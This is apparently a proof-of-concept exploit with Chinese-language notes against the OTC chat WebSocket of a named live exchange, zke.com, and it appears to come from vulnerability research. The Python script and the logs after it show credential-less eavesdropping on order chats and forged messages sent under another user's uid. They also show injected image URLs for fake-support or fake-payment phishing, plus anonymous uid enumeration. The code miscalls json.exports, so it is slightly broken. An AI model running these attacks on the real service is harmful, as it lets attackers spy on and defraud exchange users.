# zke.com OTC 聊天 WebSocket 零鉴权 —— 匿名订阅 + 伪造投递
# 实测环境：Linux + python websocket-client，直连源站（no_proxy），SNI=ws2.zke.com
# pip install websocket-client

#!/usr/bin/env python3
import base64
import json
import sys
import threading
import time

import websocket

HOST = "ws2.zke.com"          # 源站 13.113.110.183 / 54.249.91.39，AWS ALB，无 CF
ORIGIN = "https://evil.example"  # 服务端不校验 Origin，任意值均可


def b64(s: str) -> str:
    return base64.b64encode(s.encode()).decode()


def ws_url(to_uid: str, from_uid: str) -> str:
    # 频道键 = base64(收件uid + 发件uid)；顺序反了收不到
    return f"wss://{HOST}/otc-chat/chatServer/{b64(to_uid + from_uid)}"


def connect(to_uid: str, from_uid: str, timeout=60):
    """零凭据握手：不带 Cookie / 不带 Token，只带一个伪造 Origin。"""
    return websocket.create_connection(
        ws_url(to_uid, from_uid),
        timeout=timeout,
        header=[f"Origin: {ORIGIN}"],
        suppress_origin=False,
        http_proxy_host=None,   # 必须直连，代理会丢 WS upgrade
    )


def listener(to_uid, from_uid, stop_at, out, tag="TARGET"):
    ws = connect(to_uid, from_uid)
    print(f"[+] {tag} subscribed {ws_url(to_uid, from_uid)} (no creds)")
    n = 0
    while time.time() < stop_at:
        try:
            ws.settimeout(1.0)
            raw = ws.recv()
        except websocket.WebSocketTimeoutException:
            continue
        except Exception as e:
            print(f"[-] {tag} closed: {e!r}")
            break
        if not raw:
            continue
        n += 1
        print(f"[{tag}] frame#{n}: {raw}")
        out.append(raw)
    try:
        ws.close()
    except Exception:
        pass
    print(f"[*] {tag} total frames = {n}")


def forge(from_uid, to_uid, sender_conn_key="123456789012", content=None):
    """在无关频道上发帧，服务端按帧内 to/from 定向投递到 b64(to+from) 频道。
    chatId 传空，服务端会重写为自增 id（说明消息落库）。"""
    content = content or f"ZZQ-CONTROL-CANARY-{int(time.time()*1000)}"
    ws = connect(sender_conn_key, sender_conn_key)   # 频道本身与被验证会话无关
    frame = {
        "chatId": "",
        "message": {
            "content": content,
            "from": str(from_uid),
            "to": str(to_uid),
            "orderId": "0",
            "time": int(time.time() * 1000),
            "contentType": "1",
        },
        "type": "message",
    }
    print(f"[>] send forged frame: {json.exports(frame, ensure_ascii=False)}")
    ws.send(json.exports(frame))
    ws.close()
    return content


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "listen"
    a, b = sys.argv[2], sys.argv[3]

    if mode == "listen":
        # python3 x.py listen <to_uid> <from_uid>
        out = []
        listener(a, b, time.time() + 60, out)

    elif mode == "forge":
        # python3 x.py forge <to_uid> <victim_from_uid> <sender_uid>
        sender = sys.argv[4]
        out = []
        t = threading.Thread(target=listener, args=(a, b, time.time() + 20, out))
        t.start()
        time.sleep(2)                      # 先订阅再发
        canary = forge(b, a)               # from=victim, to=target
        t.join()
        hit = any(canary in x for x in out)
        print(f"[=] forged_delivered={hit} frames={len(out)}")
        # 对照：同时订阅一个无关频道（如 b64(a+'00000000')）应为 0 帧，
        # 用来排除「广播/误报」，实测该对照确实 0 帧。

    else:
        print("usage: listen <to_uid> <from_uid> | forge <to_uid> <from_uid> <sender_uid>")


if __name__ == "__main__":
    main()

# ---------------------------------------------------------------------------
# 原始手工复现（curl 只能看 101，收发必须用 WS 客户端）
# 1) 订阅：GET wss://ws2.zke.com/otc-chat/chatServer/ODcwNzEyMzU1MTczNTI= HTTP/1.1
#          Host: ws2.zke.com  Upgrade: websocket  Connection: Upgrade
#          Sec-WebSocket-Version: 13  Origin: https://evil.example
#          （无 Cookie / 无 Token）→ HTTP/1.1 101 Switching Protocols
#    该路径 = b64("870712" + "35517352")
# 2) 伪造：另开 wss://ws2.zke.com/otc-chat/chatServer/MTIzNDU2Nzg5MDEy（b64("123456789012")，无关路径）
#    发送 {"chatId":"","message":{"content":"ZZQ-CONTROL-CANARY","from":"35517352","to":"870712",
#          "orderId":"0","time":1794965088046,"contentType":"1"},"type":"message"}
# 3) 订阅端实时收到：
#    {"chatId":852213,"message":{"orderId":"0","from":"35517352","to":"870712",
#     "time":1794965088046,"contentType":"1","content":"ZZQ-CONTROL-CANARY"},"type":"message"}
#    chatId 由服务端自增分配（客户端传的 "" 被丢弃）→ 消息已落库
# 4) 对照：订阅 b64("870712"+"33938692") 同时发同帧，14s 内 0 帧 → 定向投递，非广播
# 5) 边界：from/to 用不存在 uid → 不投递；说明服务端只校验 uid 存在性，不校验身份/归属
# 6) 历史消息 REST（当前被拦，勿重复投入）：
#    POST https://otcapi.zke.com/chatMsg/message  或  /fe-otc-api/chatMsg/message
#    body {"fromId":"<from>","toId":"<to>","orderId":"0"}
#    匿名 / 合法 exchange-token / Authorization Bearer / token / otc-token / access-token / X-Token
#    / Cookie(__Secure-saas_v2_access_ttl 等) / 加 companyId 共 11 种变体 → 一律
#    {"code":"3","msg":"用户未登录"}；/chatMsg/{list,history,unread} → Spring 404
# ---------------------------------------------------------------------------

# ===========================================================================
# 补充实测（task#11 / finding_id=248，2026-11-18 13:28–13:38 UTC）
# 环境：Linux Python 原始 TLS WebSocket 客户端，直连 13.113.110.183（Host=ws2.zke.com），无任何凭据
#
# A. 房号构造与顺序（对上面脚本注释的修正）
#    房号 = base64(fromUid + toUid) 的两个 uid 直接拼接，无分隔、无签名、无会话绑定；
#    服务端按 uid 对匹配，顺序无关：b64("3551737335517351") 与 b64("3551735135517373")
#    均能加入同一对会话；且任意段（含无效 base64）都会返 101。
#      python3 -c "import base64;print(base64.b64encode(b'3551737335517351').decode())"
#      # => MzU1MTczNzMzNTUxNzM1MQ==
#
# B. 原始握手（curl 只能看到 101，收发需 WS 客户端）
#    GET /otc-chat/chatServer/MzU1MTczNzMzNTUxNzM1MQ== HTTP/1.1
#    Host: ws2.zke.com
#    Upgrade: websocket
#    Connection: Upgrade
#    Sec-WebSocket-Key: <rand>
#    Sec-WebSocket-Version: 13
#    Origin: https://www.zke.com
#    → HTTP/1.1 101 Switching Protocols
#    （路径发现：GET /otc-chat/chatServer → 404；GET /otc-chat/chatServer/123 → 101）
#
# C. 双连接互证：A/B 两条独立匿名连接（不同 Sec-WebSocket-Key）加入同一房号
#    连接 A 发：
#      {"chatId":"","message":{"content":"i4676 match","from":"35517373","to":"35517351",
#       "orderId":"1","time":1795008994186,"contentType":"1"},"type":"message"}
#    连接 B 实时收到同一帧（匿名成员之间广播，等价于可被动窃听该订单会话）
#
# D. 身份冒充（核心）：连接 A 以 from=35517351（该 uid 属于对方，不是 A 自己）发：
#      {"chatId":"","message":{"content":"i4676 swapped","from":"35517351","to":"35517373",
#       "orderId":"1","time":1795009015205,"contentType":"1"},"type":"message"}
#    对端收到 {"chatId":852271,"message":{"orderId":"1","from":"35517351","to":"35517373",
#              "content":"i4676 swapped"},"type":"message"}
#    → 服务端只对照 URL 房号里的 uid 对，完全不校验发送者身份；chatId 由服务端分配。
#
# E. 校验点定位：from=870712,to=33938692（与 URL 房号不符）→ 对端无任何推送（静默丢弃）。
#    结论：校验的是"消息 from/to 是否等于 URL 房号解出的 uid 对"，不是"发送者是谁"。
#
# F. 钓鱼/社工向量：contentType="2" 时 content 被当作图片 URL，客户端按 img 渲染：
#      {"chatId":"","message":{"content":"https://<attacker-canary>/x.png",
#       "from":"35517373","to":"35517351","orderId":"1","contentType":"2"},"type":"message"}
#    对端原样收到并被渲染 → 结合 D 的冒充身份，可在买卖双方订单窗口投递任意图片（假客服/假收款码/钓鱼页引导）。
#
# G. 频控与监听边界：
#    连续发送 → {"message":{"content":"The frequency of sending messages is too high, please try again later"}}
#    服务端不重放历史：匿名加入一对无活跃会话的 uid 房间（35516152<->33249262）同样 101，25s 无消息。
#
# H. 前置：uid 可匿名枚举（OTC 公开接口 person_home_page 存在性 oracle、kol_follow_user_list），
#    故"知道两个真实 uid"不构成实际门槛。
# ===========================================================================